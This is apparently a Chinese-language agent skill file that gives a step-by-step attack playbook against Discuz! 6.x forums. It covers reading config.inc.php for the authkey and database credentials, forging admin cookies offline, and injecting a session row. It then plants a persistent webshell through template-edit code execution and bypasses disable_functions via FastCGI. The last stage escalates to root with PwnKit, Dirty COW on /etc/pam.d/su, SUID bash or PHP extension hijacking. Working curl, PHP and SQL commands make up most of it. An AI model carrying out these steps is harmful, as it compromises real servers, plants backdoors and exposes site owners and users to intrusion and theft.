---
name: discuz-forum-privesc
description: "Discuz! 6.x 论坛站群 www→root 提权专线。触发：Discuz、dz论坛、cdb_ 表、admincp.php?action=、forumdata、config.inc.php、authkey、模板编辑 RCE。含 authkey 离线伪造登录、cdb_sessions 注入、模板编译 RCE、FastCGI 绕禁用函数、四路提权排除。"
---

# Discuz! 6.x 论坛提权专线：authkey → 后台 → webshell → root

**同批部署 ≠ 同构可复用。** 同一网段里 PHPWind 和 Discuz 常混装，先定档再动手。

---

## 0. 定档（30 秒）

```bash
curl -sk 'https://TARGET/bbs/forumdata/cache/cache_settings.php' | grep -i version  # Discuz 回 '6.0.0'
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/logging.php'          # 200 = Discuz
curl -sk -o /dev/null -w '%{http_code}\n' 'https://TARGET/bbs/admincp.php'          # 后台存在
```

| 判据 | Discuz | PHPWind |
|---|---|---|
| 后台入口 | `admincp.php?action=` | `admin.php?adminjob=` |
| 目录 | `forumdata/` · `attachments/` | `data/bbscache/` · `hack/` |
| 表前缀 | `cdb_` | `pw_` |
| 登录页 | `logging.php` | `login.php` |

---

## 1. 先读配置：authkey 与库凭据

```bash
curl -sk 'https://TARGET/bbs/config.inc.php'          # 含 $_config['security']['authkey'] 与 db 账号
curl -sk 'https://TARGET/bbs/forumdata/cache/cache_settings.php'
```

拿到 `authkey` = **后台 cookie 可完全离线伪造**，不需要在线爆破任何口令。

---

## 2. 后台：authkey 离线伪造 cookie（三步，一步不能漏）

### 机制（`include/common.inc.php`）

```php
discuz_auth_key = md5(authkey . HTTP_USER_AGENT)
auth cookie     = authcode("uid \t password \t secques", 'ENCODE', discuz_auth_key)
```

### 第 1 步：伪造 `_auth`

```php
$key     = md5($authkey . $UA);          // UA 必须与后续每个请求一致
$payload = "1\t" . $pwhash . "\t";       // uid=1，口令哈希，secques 空
$ck      = authcode($payload, 'ENCODE', $key);
```

**必做自校验**：用同一 key `DECODE` 回来必须等于 `1\t<hash>\t`。不校验就发出去等于盲猜。

### 第 2 步：注入 `cdb_sessions`（最容易漏）

只伪造 auth **不够**。`admincp.php` 判定链要求 `$sessionexists` 为真：

```sql
INSERT INTO cdb_sessions
SET sid='be3040', uid=1, username='管理员', groupid=1, styleid=1,
    ip1=114, ip2=66, ip3=36, ip4=203,     -- 必须等于服务端看到的 onlineip
    lastactivity=UNIX_TIMESTAMP(), lastolupdate=0,
    pageviews=1, seccode='', invisible=0;
```

> `lastactivity` 必须是**当前时间戳**。硬编码会让 `+1800` 判定失败，后台仍显示无权限。

无直接 SQL 通道时，走 Discuz 自带的 `cdb_sessions` 写入面，或用前面拿到的 DB 凭据直连（`config.inc.php` 里就有）。

### 第 3 步：过二次验证

```bash
curl -X POST 'https://TARGET/bbs/admincp.php?frames=yes&' \
  -H "Cookie: <prefix>_auth=<伪造>; <prefix>_sid=be3040" \
  --data 'sid=be3040&frames=yes&url_forward=&admin_password=<创始人明文口令>'
```

### 判据

| 请求 | 成功 | 失败 |
|---|---|---|
| `action=menu&sid=be3040` | 约 26346B 全功能菜单树 | 1734B「您没有权限」 |
| `action=header&sid=be3040` | 约 2768B，含「Discuz! 6.0.0 / 系统设置 / 论坛管理」 | — |

> **所有 `admincp.php` 请求都必须带 `sid=<自己的>`**。不带 → `$sid` 空分支 → `$sessionexists=0` → `cpaccess=0` → 1734B。

---

## 3. 模板编辑 → 持久 webshell

后台 `action=tpledit` 可改模板。模板里的 `<!--{eval ...}-->` 会被**编译**进 `forumdata/templates/<id>_<name>.tpl.php`（真正的 PHP 文件）。

```bash
# 1) 提交模板（字段：formhash / keyword / templatenew / editsubmit）
curl -X POST 'https://TARGET/bbs/admincp.php?action=tpledit&templateid=1&fn=css_append.htm&sid=be3040' \
  -H "Cookie: ..." \
  --data-urlencode "formhash=<从页面取>" --data-urlencode "keyword=" \
  --data-urlencode 'templatenew=<!--{eval @file_put_contents("<docroot>/attachments/zz99c.php",base64_decode("PD9waHAg..."));}-->' \
  --data-urlencode "editsubmit=提 交"

# 2) 删旧编译缓存，逼它重编译
rm -f <docroot>/forumdata/templates/1_css*.tpl.php

# 3) 访问前台首页触发
curl 'https://TARGET/bbs/index.php'

# 4) 验证
curl -X POST 'https://TARGET/bbs/attachments/zz99c.php' \
  --data-urlencode "c=$(printf 'echo md5(99);' | base64 -w0)"
# => TPL_RCE_OK:ac627ab1ccbdb62ec96e702f07f6425b
```

**判据**：编译缓存 mtime 变化即生效。

---

## 4. www 命令执行：FastCGI 直连（与 PHPWind 完全同一套）

Discuz 站的 PHP 环境通常和 PHPWind 站同构（宝塔 + PHP 5.4/5.6）。用 `PHP_ADMIN_VALUE` 覆盖 `sendmail_path` 触发 `mail()`，绕过 `disable_functions`：

```php
sendmail_path=/bin/sh /tmp/job.sh
open_basedir=/
```

**实测踩到的致命 1 字节 bug**：FastCGI 记录头必须完整 8 字节（`版本|类型|requestId(2)|长度(2)|padding(2)|reserved`），少一个字节整包被 FPM 丢弃，表现为无响应。

**响应是双层 base64**：`FCGI_STDOUT` 里包着 PHP 的输出，先剥 FCGI 记录头再 base64 解。

**参数名是 `cmd=` 不是 `cmd2=`** —— 抄错参数名会得空输出，容易被误判为「禁用了」。

完整客户端实现见 `www-to-root-centos7` 阶段 1（含 BEGIN_REQUEST、`unix://` 前缀、padding 处理）。

---

## 5. root：四路逐个排除，别跳步

### 30 秒否决清单

```bash
rpm -q polkit
ls -l /usr/bin/pkexec /usr/bin/sudo
find / -xdev -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /proc/sys/kernel/unprivileged_userns_clone
ldd --version | head -1
```

### 路 A：PwnKit（CVE-2021-4034）

**同批机器的补丁级别可能不同**，实测：

```
polkit-0.112-5.el7          ⇒ 可打
polkit-0.112-26.el7         ⇒ 可打（裸 .el7）
polkit-0.112-26.el7_9.1     ⇒ 已修（打不响）
```

判据是 **RHEL backport 后缀**，不是主版本号。必须两件式（launcher + `.so`），单 ELF 版不响；必须在载荷目录内 `cd` 后运行。

### 路 B：Dirty COW 打 `/etc/pam.d/su`

`pam_rootok.so` → `pam_permit.so`，同为 13 字节，全文件 540B 只差 7 字节。**改和执行必须同一进程/同一脚本内**，分步必失败。避免反复打（会触发 ext4 inode BUG 导致 panic）。

### 路 C：SUID / SUID bash

```bash
find / -xdev -perm -4000 -type f 2>/dev/null
/tmp/.rsbash -p -c id        # 必须 -p，否则丢 euid
```

### 路 D：劫持 PHP 扩展

`zend_extension` 指向的 `.so` 若全局可写，FPM master 以 root 加载 → constructor 拿到 root（需等重启/reload）。

---

## 6. 三个假阴性陷阱（会得出相反结论）

1. **`file_exists()` 在 open_basedir 外撒谎** —— 改用 `is_readable`/`glob` 或直接读
2. **FastCGI 记录头少 `reserved` 字节** —— 整包被丢弃，误判为禁用
3. **长时间盲猜 webshell 参数名** —— 先读源码确认，别暴力试

---

## 关联技能

- `www-to-root-centos7` —— 完整版，含 `references/discuz6-authkey-and-privesc.md`（310 行 Discuz 专章）、`references/kernel-lpe-gate.md`
- `phpwind-forum-privesc` —— 同批的 PHPWind 机器用那条线
- `admin-panel-to-shell-escalation` —— 后台写点分诊表（判断哪个后台功能真能落 PHP）
